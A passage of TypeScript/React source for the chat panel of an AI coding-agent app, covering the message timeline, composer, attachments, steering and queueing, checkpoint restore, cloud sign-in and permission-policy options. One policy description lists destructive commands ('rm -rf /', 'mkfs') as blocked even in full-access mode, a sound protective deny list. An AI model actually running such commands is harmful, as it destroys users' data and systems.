/** AI chat panel: message timeline, streaming, composer with attachments.
 *
 *  `variant="side"` is the narrow column next to the editor (Code layout);
 *  `variant="full"` is the centered, chat-dominant column (Chat layout). */
import { BUILTIN_PURPOSE } from "@/lib/agentProfiles";
import { memo, useEffect, useLayoutEffect, useMemo, useRef, useState } from "react";
import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { open as openDialog } from "@tauri-apps/plugin-dialog";
import { getCurrentWebview } from "@tauri-apps/api/webview";
import { getCurrentWindow } from "@tauri-apps/api/window";
import { useShallow } from "zustand/react/shallow";
import {
  ArrowDown,
  ArrowUp,
  Bot,
  Check,
  ChevronDown,
  ChevronUp,
  ChevronRight,
  Copy,
  History,
  ListPlus,
  MessageSquarePlus,
  Navigation,
  Paperclip,
  PenLine,
  Pause,
  Play,
  ShieldCheck,
  Cpu,
  CornerDownLeft,
  Square,
  Undo2,
  Wrench,
  X,
  Zap,
} from "lucide-react";
import { lastSessionKey, useChat, type QueuedMessage, type SteeringMessage } from "@/stores/chat";
import { useSkills } from "@/stores/skills";
import { useApp } from "@/stores/app";
import { useEditor } from "@/stores/editor";
import { useProviders } from "@/stores/providers";
import { useCloud } from "@/stores/cloud";
import { api, type ApprovalRecord, type ImageAttachment, type MessageRecord, type ToolRunRecord } from "@/lib/ipc";
import { imageUrl, prepareImage } from "@/lib/images";
import { Badge, IconButton, Spinner } from "@/components/ui";
import { TodoDock, ToolRunCard } from "./ToolRunCard";
import { ApprovalCard } from "./ApprovalCard";
import { ContextMeter } from "./ContextMeter";
import { CloudChip } from "./CloudChip";
import { confirmAction } from "@/lib/confirm";
import {
  CLOUD_DEFAULT_MODEL,
  CLOUD_PROVIDER_ID,
  DEVICE_CONFLICT_TEXT,
  forgetRevokedCloudToken,
  isDeviceConflict,
  openCloudSettings,
  signInToCloud,
} from "@/lib/cloud";
import { GoogleMark } from "@/components/GoogleMark";
import { ADD_TO_CHAT_EVENT, usePathDrop, type DraggedPath } from "@/lib/pathDrag";
import { t, tn } from "@/lib/i18n";

export type ChatVariant = "side" | "full";

const STATUS_LABEL: Record<string, string> = {
  idle: "",
  thinking: "Thinking…",
  streaming: "Writing…",
  running_tool: "Running tools…",
  waiting_approval: "Waiting for you…",
};

const POLICY_OPTIONS: {
  value: "safe" | "balanced" | "yolo";
  label: string;
  desc: string;
}[] = [
  {
    value: "safe",
    label: "Safe",
    desc: "Ask before every file write, deletion, and command.",
  },
  {
    value: "balanced",
    label: "Balanced",
    desc: "File edits apply immediately; commands and deletions still ask.",
  },
  {
    value: "yolo",
    label: "Full access",
    desc: "Always allow — no prompts at all. Edits, deletions, commands, git push/pull, sensitive files like .env and files outside the project run automatically. Only catastrophic commands (rm -rf /, mkfs, …), system folders and secret files outside the project stay blocked.",
  },
];

const SUGGESTIONS = [
  "Explain the architecture of this project",
  "Find and fix failing tests",
  "Review the uncommitted changes for bugs",
  "Add error handling to the most fragile module",
];

const MAX_ATTACHMENTS = 10;
/** Matches `agent-runtime::MAX_IMAGES`. */
const MAX_IMAGES = 6;

/** Must match `PAUSE_MARKER` in crates/agent-runtime. */
const PAUSE_MARKER = "⏸ **Paused.**";
/** Must match `COMPACTION_MARKER` in crates/agent-runtime/src/context.rs. */
const COMPACTION_MARKER = "📋 **Summary of earlier conversation**";
const CONTINUE_PROMPT = "Continue where you left off.";

export function ChatPanel({ variant = "side" }: { variant?: ChatVariant }) {
  const workspace = useApp((s) => s.workspace);
  const full = variant === "full";
  const chat = useChat(
    useShallow((s) => ({
      sessions: s.sessions,
      activeSessionId: s.activeSessionId,
      messages: s.messages,
      toolRuns: s.toolRuns,
      approvals: s.approvals,
      profiles: s.profiles,
      status: s.status,
      statusDetail: s.statusDetail,
      lastError: s.lastError,
      hasStreaming: s.streaming !== null,
      sessionsLoaded: s.sessionsLoaded,
    })),
  );
  const queued = useChat((s) => (s.activeSessionId ? s.queued[s.activeSessionId] : undefined)) ?? NONE_QUEUED;
  const steering = useChat((s) => (s.activeSessionId ? s.steering[s.activeSessionId] : undefined)) ?? NONE_STEERING;
  const queueHeld = useChat((s) => (s.activeSessionId ? s.queueHeld[s.activeSessionId] === true : false));
  const openFile = useEditor((s) => s.openFile);
  const openDiff = useEditor((s) => s.openDiff);

  // The built-in chat needs a JenderalCode Cloud AI sign-in (agent-CLI tabs don't).
  const cloud = useCloud(useShallow((s) => ({ account: s.account, loaded: s.loaded, error: s.error })));
  useEffect(() => {
    if (!useCloud.getState().loaded) void useCloud.getState().refresh();
  }, []);
  const cloudSignedOut = cloud.loaded && !cloud.account && !cloud.error;

  const [input, setInput] = useState("");
  const [attachments, setAttachments] = useState<string[]>([]);
  const [images, setImages] = useState<ImageAttachment[]>([]);
  const [notice, setNotice] = useState<string | null>(null);
  /** "Enhance prompt" is running, and the draft it replaced (for Undo). */
  const [enhancing, setEnhancing] = useState(false);
  const [enhanceUndo, setEnhanceUndo] = useState<string | null>(null);
  const [historyMenu, setHistoryMenu] = useState(false);
  const textareaRef = useRef<HTMLTextAreaElement>(null);
  const composerRef = useRef<HTMLDivElement>(null);
  /** Files from the OS are being dragged over the composer. */
  const [dragOver, setDragOver] = useState(false);
  const slash = useSlashMenu(input, setInput);
  const mention = useMentionMenu(input, setInput, textareaRef, (path) => addAttachments([path]));

  const session = chat.sessions.find((s) => s.id === chat.activeSessionId) ?? null;
  const modelsOf = useProviders((s) => s.modelsOf);
  // `false` only when the provider says the model has no vision; unknown is allowed.
  const vision = session?.provider_id
    ? modelsOf(session.provider_id).find((m) => m.name === session.model_name)?.capabilities.vision
    : undefined;
  const busy = chat.status !== "idle";
  const draftKey = `jcode:draft:${chat.activeSessionId ?? "none"}`;

  // signed out by the router for using one free account on two devices
  const deviceConflict = isDeviceConflict(chat.lastError);
  useEffect(() => {
    if (deviceConflict) void forgetRevokedCloudToken();
  }, [deviceConflict]);
  // The backend refused a send without a Cloud sign-in: show the sign-in card.
  const cloudRefused = /cloud_signed_out/.test(chat.lastError ?? "");
  useEffect(() => {
    if (cloudRefused) void useCloud.getState().refresh();
  }, [cloudRefused]);

  // Persist drafts (PRD §9.2).

  useEffect(() => {
    setInput(localStorage.getItem(draftKey) ?? "");
    setImages([]);
  }, [draftKey]);
  useEffect(() => {
    if (input) localStorage.setItem(draftKey, input);
    else localStorage.removeItem(draftKey);
  }, [input, draftKey]);

  // Auto-grow the composer up to a cap.
  useLayoutEffect(() => {
    const el = textareaRef.current;
    if (!el) return;
    // Room for a few lines even when empty; a scrollbar only past the cap.
    const [min, max] = full ? [88, 300] : [52, 200];
    el.style.height = "auto";
    el.style.height = `${Math.min(Math.max(el.scrollHeight, min), max)}px`;
    el.style.overflowY = el.scrollHeight > max ? "auto" : "hidden";
  }, [input, full]);

  // Ensure a session exists for this workspace.
  // Waits for the session list, so a project reopened at startup does not
  // get a fresh session; prefers the session last open in the project.
  useEffect(() => {
    if (!workspace || !chat.sessionsLoaded) return;
    const st = useChat.getState();
    const active = st.sessions.find((s) => s.id === st.activeSessionId);
    if (active && active.workspace_id === workspace.id) return;
    const last = localStorage.getItem(lastSessionKey(workspace.id));
    const existing =
      st.sessions.find((s) => s.id === last && s.workspace_id === workspace.id) ??
      st.sessions.find((s) => s.workspace_id === workspace.id);
    if (existing) void st.selectSession(existing.id);
    else void st.newSession(workspace.id);
  }, [workspace?.id, chat.activeSessionId, chat.sessions.length, chat.sessionsLoaded]);

  useEffect(() => {
    if (!notice) return;
    const t = setTimeout(() => setNotice(null), 4000);
    return () => clearTimeout(t);
  }, [notice]);

  /** While the agent works, Enter queues the message (sent when the turn
   *  ends) and ⌘/Ctrl+Enter steers the running turn with it. */
  // The undo offer ends when the draft is sent or cleared.
  useEffect(() => {
    if (!input.trim()) setEnhanceUndo(null);
  }, [input]);

  /** Rewrite the draft with the session's model; the user reviews it here. */
  const enhance = async () => {
    const sid = chat.activeSessionId;
    const draft = input;
    if (!sid || !draft.trim() || enhancing) return;
    setEnhancing(true);
    setNotice(null);
    try {
      const better = await api.enhancePrompt(sid, draft);
      setInput(better);
      setEnhanceUndo(draft);
      textareaRef.current?.focus();
    } catch (e) {
      setNotice(t("Could not enhance the prompt: {error}", { error: String(e) }));
    } finally {
      setEnhancing(false);
    }
  };

  const send = async (override?: string, mode: "send" | "steer" = "send") => {
    const text = (override ?? input).trim();
    const pics = override === undefined ? images : [];
    if ((!text && pics.length === 0) || !chat.activeSessionId || cloudSignedOut) return;
    const files = attachments;
    setInput("");
    setAttachments([]);
    if (override === undefined) setImages([]);
    if (busy) {
      if (mode === "steer" && files.length === 0 && pics.length === 0) {
        await useChat.getState().steer(text);
      } else {
        if (mode === "steer") setNotice(t("Messages with files or images can't steer; queued for after this turn."));
        useChat.getState().enqueue(text, files, pics);
      }
      return;
    }
    try {
      await useChat.getState().send(text, files, pics);
    } catch (e) {
      setNotice(String(e));
      setInput(text);
      setAttachments(files);
      setImages(pics);
    }
  };

  /** Pasted or dropped images, scaled down for the model. */
  const addImages = async (blobs: Blob[]) => {
    if (blobs.length === 0) return;
    if (vision === false) {
      setNotice(
        session?.model_name
          ? t("{model} does not accept images. Pick a model with vision to send them.", { model: session.model_name })
          : t("This model does not accept images. Pick a model with vision to send them."),
      );
      return;
    }
    const room = MAX_IMAGES - images.length;
    if (room <= 0) return setNotice(t("At most {n} images per message.", { n: MAX_IMAGES }));
    try {
      const prepared = await Promise.all(blobs.slice(0, room).map(prepareImage));
      setImages((cur) => [...cur, ...prepared].slice(0, MAX_IMAGES));
      if (blobs.length > room) setNotice(t("At most {n} images per message.", { n: MAX_IMAGES }));
    } catch (e) {
      setNotice(t("Could not read the image: {error}", { error: String(e) }));
    }
  };

  const onPaste = (e: React.ClipboardEvent) => {
    const blobs = [...e.clipboardData.items]
      .filter((i) => i.kind === "file" && i.type.startsWith("image/"))
      .map((i) => i.getAsFile())
      .filter((f): f is File => f !== null);
    if (blobs.length === 0) return; // plain text paste
    e.preventDefault();
    void addImages(blobs);
  };

  const addAttachments = (paths: string[]) =>
    setAttachments((a) => {
      const next = [...a];
      for (const p of paths) if (!next.includes(p) && next.length < MAX_ATTACHMENTS) next.push(p);
      return next;
    });

  /** Attach OS file paths (dialog or drop): project files as `@` chips,
   *  images as images, anything else as its path typed into the message. */
  const attachPaths = async (list: string[]) => {
    if (!workspace || !list.length) return;
    try {
      // The backend checks containment on canonical paths (symlinks,
      // drive-letter case); images from outside the project come back as pixels.
      const picked = await api.resolvePickedAttachments(list);
      addAttachments(picked.relative);
      if (picked.images.length) await addImages(picked.images.map(imageBlob));
      if (picked.rejected.length) {
        const text = picked.rejected.map((p) => (/\s/.test(p) ? `"${p}"` : p)).join(" ");
        setInput((cur) => `${cur}${cur && !/\s$/.test(cur) ? " " : ""}${text} `);
        textareaRef.current?.focus();
      }
    } catch (e) {
      setNotice(t("Could not attach the files: {error}", { error: String(e) }));
    }
  };

  const pickFiles = async () => {
    if (!workspace) return;
    const selected = await openDialog({
      multiple: true,
      directory: false,
      defaultPath: workspace.root_path,
      title: t("Attach files"),
    });
    await attachPaths(Array.isArray(selected) ? selected : selected ? [selected] : []);
  };

  // Files dropped from Finder/Explorer arrive as a native drag-drop event
  // with paths (HTML drop events never see them); only drops on this
  // composer count. Positions are physical px; the webview is zoomed natively.
  const attachRef = useRef(attachPaths);
  attachRef.current = attachPaths;
  useEffect(() => {
    if (!workspace) return;
    let unlisten: (() => void) | undefined;
    let cancelled = false;
    const inside = async (pos: { x: number; y: number }) => {
      const el = composerRef.current;
      if (!el || el.offsetParent === null) return false;
      const scale = (await getCurrentWindow().scaleFactor()) * useApp.getState().zoom;
      const x = pos.x / scale;
      const y = pos.y / scale;
      const r = el.getBoundingClientRect();
      return x >= r.left && x <= r.right && y >= r.top && y <= r.bottom;
    };
    void getCurrentWebview()
      .onDragDropEvent(async (ev) => {
        const p = ev.payload;
        if (p.type === "leave") return setDragOver(false);
        const over = await inside(p.position);
        if (p.type === "drop") {
          setDragOver(false);
          if (over) void attachRef.current(p.paths);
        } else setDragOver(over);
      })
      .then((u) => (cancelled ? u() : (unlisten = u)));
    return () => {
      cancelled = true;
      unlisten?.();
    };
  }, [workspace]);

  /** A project path from the explorer (drag or "Add to chat"): `@path` at
   *  the caret; files are attached too (their content goes with the message). */
  const addProjectPath = ({ path, isDir }: DraggedPath) => {
    const token = `@${isDir ? `${path}/` : path}`;
    const el = textareaRef.current;
    const cur = input;
    const at = el && document.activeElement === el ? el.selectionStart : cur.length;
    const before = cur.slice(0, at);
    const after = cur.slice(at);
    const lead = before && !/\s$/.test(before) ? " " : "";
    const text = `${before}${lead}${token} ${after.replace(/^ /, "")}`;
    setInput(text);
    if (!isDir) addAttachments([path]);
    const pos = before.length + lead.length + token.length + 1;
    requestAnimationFrame(() => {
      textareaRef.current?.focus();
      textareaRef.current?.setSelectionRange(pos, pos);
    });
  };
  usePathDrop(composerRef, addProjectPath);
  const addPathRef = useRef(addProjectPath);
  addPathRef.current = addProjectPath;
  useEffect(() => {
    const onAdd = (e: Event) => {
      // Only the composer on screen (both layouts may be mounted).
      if (composerRef.current?.offsetParent == null) return;
      addPathRef.current((e as CustomEvent<DraggedPath>).detail);
    };
    window.addEventListener(ADD_TO_CHAT_EVENT, onAdd);
    return () => window.removeEventListener(ADD_TO_CHAT_EVENT, onAdd);
  }, []);

  const onDrop = (e: React.DragEvent) => {
    e.preventDefault();
    const dropped = [...e.dataTransfer.files].filter((f) => f.type.startsWith("image/"));
    if (dropped.length) return void addImages(dropped);
    const text = e.dataTransfer.getData("text/plain");
    // A single-line path dragged from the explorer.
    if (text && !text.includes("\n")) addAttachments([text]);
  };

  const restoreCheckpoints = async () => {
    if (!chat.activeSessionId) return;
    const cps = await api.listCheckpoints(chat.activeSessionId);
    if (!cps.length) {
      setNotice(t("No checkpoints for this session yet."));
      return;
    }
    if (
      await confirmAction(
        tn(
          cps.length,
          "Restore {n} file to its state before this session's agent edits? Current changes to that file will be overwritten.",
          "Restore {n} files to their state before this session's agent edits? Current changes to those files will be overwritten.",
        ),
      )
    ) {
      const n = await api.restoreCheckpoints(chat.activeSessionId);
      setNotice(tn(n, "Restored {n} file.", "Restored {n} files."));
    }
  };

  const timeline = useMemo(
    () => buildTimeline(chat.messages, chat.toolRuns, chat.approvals),
    [chat.messages, chat.toolRuns, chat.approvals],
  );
  const empty = timeline.length === 0 && !chat.hasStreaming;
  const column = full ? "mx-auto w-full max-w-6xl 2xl:max-w-7xl" : "";

  return (
    <div className="flex h-full min-h-0 flex-col bg-white dark:bg-neutral-950">
      {/* Header */}
      <div className="relative flex h-10 shrink-0 items-center gap-1.5 border-b border-neutral-200 px-3 dark:border-neutral-800">
        <span className="min-w-0 truncate font-display text-[16px] font-semibold" title={session?.title}>
          {session?.title ?? t("New conversation")}
        </span>
        <div className="ml-auto flex items-center gap-0.5">
          {!full && (
            <div className="relative">
              <IconButton title={t("Session history")} onClick={() => setHistoryMenu(!historyMenu)}>
                <History size={13} />
              </IconButton>
              {historyMenu && (
                <Menu wide align="right" onClose={() => setHistoryMenu(false)}>
                  {chat.sessions
                    .filter((s) => s.workspace_id === workspace?.id)
                    .slice(0, 12)
                    .map((s) => (
                      <MenuItem
                        key={s.id}
                        active={s.id === chat.activeSessionId}
                        onClick={async () => {
                          await useChat.getState().selectSession(s.id);
                          setHistoryMenu(false);
                        }}
                      >
                        <span className="max-w-56 truncate">{s.title}</span>
                      </MenuItem>
                    ))}
                </Menu>
              )}
            </div>
          )}
          <IconButton title={t("Restore files to pre-agent state (checkpoints)")} onClick={() => void restoreCheckpoints()}>
            <Undo2 size={13} />
          </IconButton>
          <IconButton
            title={t("New conversation")}
            onClick={() => workspace && void useChat.getState().newSession(workspace.id)}
          >
            <MessageSquarePlus size={13} />
          </IconButton>
        </div>
      </div>

      {chat.lastError && (
        <div className="flex items-start gap-2 border-b border-red-500/30 bg-red-500/10 px-3 py-1.5 text-[13px] text-red-400">
          <span className="min-w-0 flex-1 break-words">
            {isDeviceConflict(chat.lastError) ? t(DEVICE_CONFLICT_TEXT) : chat.lastError}
          </span>
          {isDeviceConflict(chat.lastError) && (
            <button
              className="shrink-0 rounded border border-red-500/40 px-1.5 font-medium hover:bg-red-500/20"
              onClick={openCloudSettings}
            >
              {t("Sign in again")}
            </button>
          )}
          {/no_active_pass|insufficient_quota/.test(chat.lastError) && (
            <button
              className="shrink-0 rounded border border-red-500/40 px-1.5 font-medium hover:bg-red-500/20"
              onClick={openCloudSettings}
            >
              {t("Buy a plan")}
            </button>
          )}
          <button
            className="shrink-0 rounded px-1 hover:bg-red-500/20"
            title={t("Dismiss")}
            onClick={() => useChat.setState({ lastError: null })}
          >
            <X size={11} />
          </button>
        </div>
      )}

      {/* Messages */}
      <ScrollFollow busy={busy} streaming={chat.hasStreaming}>
        <div className={`${column} ${full ? "px-6 py-6 lg:px-8" : "px-3 py-3"}`}>
          {empty && workspace && (
            <EmptyChat full={full} onPick={(s) => void send(s)} disabled={busy || !chat.activeSessionId} />
          )}
          {timeline.map((item, i) =>
            item.kind === "message" && item.message.role === "assistant" && item.message.content.startsWith(PAUSE_MARKER) ? (
              <PausedNotice
                key={item.id}
                text={item.message.content.slice(PAUSE_MARKER.length).trim()}
                canContinue={i === timeline.length - 1 && !busy && !chat.hasStreaming}
                onContinue={() => void send(CONTINUE_PROMPT)}
              />
            ) : item.kind === "message" ? (
              <MessageBubble key={item.id} message={item.message} full={full} onOpenFile={openFile} />
            ) : (
              <ToolGroup
                key={item.id}
                runs={item.runs}
                approvals={item.approvals}
                full={full}
                onOpenPath={(p) => void openFile(p)}
                onOpenDiff={(k, t, d) => void openDiff(k, t, d)}
              />
            ),
          )}
          <StreamingBubble full={full} />
          {busy && (
            <div className="flex items-center gap-1.5 text-[13px] text-accent-600 dark:text-accent-400">
              <Spinner className="h-3 w-3" />
              {STATUS_LABEL[chat.status] ? t(STATUS_LABEL[chat.status]) : chat.status}
              {chat.statusDetail && (
                <span className="min-w-0 truncate text-neutral-500">— {chat.statusDetail}</span>
              )}
            </div>
          )}
        </div>
      </ScrollFollow>

      {/* Composer */}
      <div
        className={`shrink-0 ${full ? "px-6 pb-5" : "border-t border-neutral-200 p-2 dark:border-neutral-800"}`}
        onDrop={onDrop}
        onDragOver={(e) => e.preventDefault()}
      >
        <div className={column}>
          {notice && (
            <div className="mb-1.5 rounded-md bg-amber-500/10 px-2.5 py-1 text-[13px] text-amber-500">{notice}</div>
          )}
          {enhanceUndo !== null && !enhancing && (
            <div className="mb-1.5 flex items-center gap-2 rounded-md bg-accent-500/10 px-2.5 py-1 text-[13px] text-accent-700 dark:text-accent-300">
              <PenLine size={11} className="shrink-0" />
              <span className="min-w-0 flex-1 truncate">{t("Prompt enhanced. Review it, then send.")}</span>
              <button
                className="font-medium underline-offset-2 hover:underline"
                onClick={() => {
                  setInput(enhanceUndo);
                  setEnhanceUndo(null);
                  textareaRef.current?.focus();
                }}
              >
                {t("Undo")}
              </button>
              <button className="text-neutral-500 hover:text-neutral-800 dark:hover:text-neutral-200" onClick={() => setEnhanceUndo(null)}>
                {t("Dismiss")}
              </button>
            </div>
          )}
          <TodoDock key={chat.activeSessionId} runs={chat.toolRuns} />
          <PendingMessages
            steering={steering}
            queued={queued}
            held={queueHeld && !busy}
            canSteer={busy}
            onSendNext={() => {
              const id = chat.activeSessionId;
              if (!id) return;
              useChat.setState((st) => ({ queueHeld: { ...st.queueHeld, [id]: false } }));
              useChat.getState().turnEnded(id);
            }}
          />
          {cloudSignedOut ? (
            <CloudSignInGate />
          ) : (
          <div
            ref={composerRef}
            data-path-drop=""
            className={`@container relative rounded-md border bg-white transition-colors focus-within:border-accent-500 dark:bg-neutral-925 ${
              dragOver ? "ticks border-accent-500" : "border-neutral-300 dark:border-neutral-700"
            } ${full ? "shadow-[0_18px_40px_-28px_rgba(0,0,0,0.55)]" : ""}`}
          >
            {dragOver && (
              <div className="pointer-events-none absolute inset-0 z-10 flex items-center justify-center rounded-md bg-accent-500/10 font-mono text-[13px] uppercase tracking-wider text-accent-600 dark:text-accent-400">
                {t("Drop to attach · project files as @, images as images, other files as paths")}
              </div>
            )}
            {images.length > 0 && (
              <div className="flex flex-wrap gap-1.5 px-2.5 pt-2">
                {images.map((img, i) => (
                  <span key={i} className="group/img relative">
                    <img
                      src={imageUrl(img)}
                      alt={t("Pasted image {n}", { n: i + 1 })}
                      className="h-14 w-14 rounded-[4px] border border-neutral-200 object-cover dark:border-neutral-700"
                    />
                    <button
                      title={t("Remove image")}
                      onClick={() => setImages((cur) => cur.filter((_, j) => j !== i))}
                      className="absolute -right-1 -top-1 hidden h-4 w-4 items-center justify-center rounded-full bg-neutral-900 text-white group-hover/img:flex dark:bg-neutral-100 dark:text-neutral-900"
                    >
                      <X size={9} />
                    </button>
                  </span>
                ))}
              </div>
            )}
            {attachments.length > 0 && (
              <div className="flex flex-wrap gap-1 px-2.5 pt-2">
                {attachments.map((a) => (
                  <span
                    key={a}
                    className="inline-flex max-w-full items-center gap-1 rounded-md bg-accent-500/10 px-1.5 py-0.5 font-mono text-[12px] text-accent-600 dark:text-accent-400"
                  >
                    <span className="truncate">{a}</span>
                    <button
                      title={t("Remove")}
                      onClick={() => setAttachments((x) => x.filter((y) => y !== a))}
                    >
                      <X size={10} />
                    </button>
                  </span>
                ))}
              </div>
            )}
            {slash.menu}
            {mention.menu}
            <textarea
              ref={textareaRef}
              value={input}
              onChange={(e) => setInput(e.target.value)}
              onPaste={onPaste}
              onKeyDown={(e) => {
                if (slash.onKeyDown(e) || mention.onKeyDown(e)) return;
                if ((e.metaKey || e.ctrlKey) && e.shiftKey && e.key.toLowerCase() === "e") {
                  e.preventDefault();
                  void enhance();
                  return;
                }
                if (e.key === "Enter" && !e.shiftKey && !e.nativeEvent.isComposing) {
                  e.preventDefault();
                  void send(undefined, e.metaKey || e.ctrlKey ? "steer" : "send");
                }
              }}
              placeholder={
                workspace
                  ? full
                    ? t("Describe what you want to build, fix, or understand…")
                    : t("Ask the agent…")
                  : t("Open a project first")
              }
              disabled={!workspace}
              readOnly={enhancing}
              rows={full ? 3 : 2}
              className={`block w-full resize-none overflow-x-hidden bg-transparent px-3 pt-3 leading-relaxed text-neutral-900 placeholder-neutral-400 focus:outline-none dark:text-neutral-200 ${
                full ? "text-[15px]" : "text-xs"
              }`}
            />
            <div className="flex min-w-0 flex-wrap items-center gap-x-0.5 gap-y-1 px-1.5 pb-1.5 pt-1">
              <IconButton className="shrink-0" title={t("Attach project files")} onClick={() => void pickFiles()}>
                <Paperclip size={13} />
              </IconButton>
              <IconButton
                title={t("Enhance prompt: rewrite the draft with this session's model ({shortcut})", { shortcut: isMac ? "⌘⇧E" : "Ctrl+Shift+E" })}
                aria-label={t("Enhance prompt")}
                disabled={!input.trim() || enhancing || !session?.model_name}
                onClick={() => void enhance()}
                className={`shrink-0 ${enhancing ? "text-accent-600 dark:text-accent-400" : ""}`}
              >
                {enhancing ? <Spinner className="h-3 w-3" /> : <PenLine size={13} />}
              </IconButton>
              <ComposerControls compact={!full} />
              <div className="ml-auto flex shrink-0 items-center gap-1 pl-1">
                <CloudChip />
                <ContextMeter />
                {busy ? (
                  <>
                    {input.trim() && (
                      <>
                        <IconButton title={t("Steer the running turn ({shortcut})", { shortcut: `${isMac ? "⌘" : "Ctrl+"}Enter` })} onClick={() => void send(undefined, "steer")}>
                          <Navigation size={13} />
                        </IconButton>
                        <IconButton title={t("Queue for after this turn (Enter)")} onClick={() => void send()}>
                          <ListPlus size={13} />
                        </IconButton>
                      </>
                    )}
                    <button
                      title={t("Stop")}
                      onClick={() => void useChat.getState().cancel()}
                      className="flex h-7 items-center gap-1 rounded-[5px] bg-red-600 px-2 font-mono text-[12px] uppercase tracking-wider text-white hover:bg-red-500"
                    >
                      <Square size={9} fill="currentColor" /> {t("Stop")}
                    </button>
                  </>
                ) : (
                  <button
                    title={t("Send (Enter · {shortcut} for a new line)", { shortcut: isMac ? "⇧⏎" : "Shift+Enter" })}
                    onClick={() => void send()}
                    disabled={(!input.trim() && images.length === 0) || !chat.activeSessionId}
                    className="flex h-7 w-7 items-center justify-center rounded-[5px] bg-accent-600 text-white transition-colors hover:bg-accent-700 disabled:bg-neutral-200 disabled:text-neutral-400 dark:bg-accent-400 dark:text-neutral-950 dark:hover:bg-accent-300 dark:disabled:bg-neutral-800 dark:disabled:text-neutral-600"
                  >
                    <ArrowUp size={13} />
                  </button>
                )}
              </div>
            </div>
          </div>
          )}
          {full && !cloudSignedOut && (
            <div className="mt-1.5 text-center text-[12px] text-neutral-400">
              {busy
                ? t("Enter to queue · {shortcut} to steer the running turn · Shift+Enter for newline", {
                    shortcut: `${isMac ? "⌘" : "Ctrl+"}Enter`,
                  })
                : vision === false
                  ? t("Enter to send · Shift+Enter for newline · @ to attach a file · drop files here")
                  : t("Enter to send · Shift+Enter for newline · @ to attach a file · drop files here · paste images")}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}

/** Shown in place of the composer while JenderalCode Cloud AI is not signed in:
 *  the built-in agent needs it, agent-CLI tabs (Claude Code, Codex…) don't. */
function CloudSignInGate() {
  const [busy, setBusy] = useState(false);
  const [error, setError] = useState<string | null>(null);
  return (
    <div className="ticks rounded-md border border-neutral-300 bg-white px-4 py-4 text-center dark:border-neutral-700 dark:bg-neutral-925">
      <div className="eyebrow text-accent-600 dark:text-accent-400">JenderalCode Cloud AI</div>
      <p className="mx-auto mt-1.5 max-w-md text-[14px] text-neutral-600 dark:text-neutral-300">
        {t(
          "Sign in with Google to chat with the built-in agent. Agent CLIs such as Claude Code or Codex keep working in their own tabs (the + button above).",
        )}
      </p>
      <button
        disabled={busy}
        onClick={async () => {
          setBusy(true);
          setError(null);
          try {
            await signInToCloud();
          } catch (e) {
            if (String(e) !== "cancelled") setError(String(e));
          } finally {
            setBusy(false);
          }
        }}
        className="mt-3 inline-flex h-8 items-center gap-2 rounded-[5px] border border-neutral-300 bg-white px-3 text-[14px] font-medium hover:bg-neutral-50 disabled:opacity-60 dark:border-neutral-700 dark:bg-neutral-900 dark:hover:bg-neutral-800"
      >
        {busy ? <Spinner className="h-3.5 w-3.5" /> : <GoogleMark />}
        {busy ? t("Waiting for the browser…") : t("Sign in with Google")}
      </button>
      {busy && (
        <button
          className="ml-2 text-[13px] text-neutral-500 hover:text-neutral-800 dark:hover:text-neutral-200"
          onClick={() => void api.cloudCancelSignIn().catch(() => {})}
        >
          {t("Cancel")}
        </button>
      )}
      {error && <p className="mt-2 text-[13px] text-red-500">{error}</p>}
    </div>
  );
}

const NONE_QUEUED: QueuedMessage[] = [];
const NONE_STEERING: SteeringMessage[] = [];
const isMac = navigator.platform.toUpperCase().includes("MAC");

/** Messages written while the agent works: steering ones waiting for the
 *  next step of the running turn, and queued ones for after it. */
function PendingMessages({
  steering,
  queued,
  held,
  canSteer,
  onSendNext,
}: {
  steering: SteeringMessage[];
  queued: QueuedMessage[];
  held: boolean;
  canSteer: boolean;
  onSendNext: () => void;
}) {
  if (steering.length === 0 && queued.length === 0) return null;
  const row = "flex items-center gap-2 px-2.5 py-1 text-[14px]";
  return (
    <div className="animate-rise mb-1.5 divide-y divide-neutral-200 overflow-hidden rounded-[5px] border border-neutral-200 bg-neutral-50 dark:divide-neutral-800 dark:border-neutral-800 dark:bg-neutral-900">
      {steering.map((m) => (
        <div key={m.id} className={row} title={t("Joins the running turn after its current step")}>
          <Navigation size={11} className="shrink-0 text-accent-600 dark:text-accent-400" />
          <span className="eyebrow shrink-0 text-accent-600 dark:text-accent-400">{t("Steer")}</span>
          <span className="min-w-0 flex-1 truncate text-neutral-700 dark:text-neutral-300">{m.text}</span>
          <Spinner className="h-3 w-3 shrink-0 text-neutral-400" />
        </div>
      ))}
      {queued.map((m, i) => (
        <div key={m.id} className={`group ${row}`}>
          <span className="eyebrow w-10 shrink-0">{i === 0 ? t("Next") : `#${i + 1}`}</span>
          <span className="min-w-0 flex-1 truncate text-neutral-700 dark:text-neutral-300">{m.text}</span>
          {m.images.length > 0 && (
            <span className="shrink-0 font-mono text-[12px] text-neutral-500">
              {tn(m.images.length, "{n} image", "{n} images")}
            </span>
          )}
          {m.attachments.length > 0 && (
            <span className="shrink-0 font-mono text-[12px] text-neutral-500">
              <Paperclip size={10} className="mr-0.5 inline" />
              {m.attachments.length}
            </span>
          )}
          {canSteer && m.attachments.length === 0 && m.images.length === 0 && (
            <button
              title={t("Steer the running turn with this message now")}
              onClick={() => void useChat.getState().steerQueued(m.id)}
              className="shrink-0 rounded-[3px] p-0.5 text-neutral-500 hover:bg-neutral-200 hover:text-accent-600 dark:hover:bg-neutral-800 dark:hover:text-accent-400"
            >
              <Navigation size={11} />
            </button>
          )}
          {queued.length > 1 && (
            <span className="flex shrink-0 opacity-40 transition-opacity group-hover:opacity-100">
              <button
                title={t("Move up")}
                disabled={i === 0}
                onClick={() => useChat.getState().moveQueued(m.id, -1)}
                className="rounded-[3px] p-0.5 text-neutral-500 hover:bg-neutral-200 hover:text-neutral-900 disabled:pointer-events-none disabled:opacity-30 dark:hover:bg-neutral-800 dark:hover:text-neutral-100"
              >
                <ChevronUp size={12} />
              </button>
              <button
                title={t("Move down")}
                disabled={i === queued.length - 1}
                onClick={() => useChat.getState().moveQueued(m.id, 1)}
                className="rounded-[3px] p-0.5 text-neutral-500 hover:bg-neutral-200 hover:text-neutral-900 disabled:pointer-events-none disabled:opacity-30 dark:hover:bg-neutral-800 dark:hover:text-neutral-100"
              >
                <ChevronDown size={12} />
              </button>
            </span>
          )}
          <button
            title={t("Remove from queue")}
            onClick={() => useChat.getState().removeQueued(m.id)}
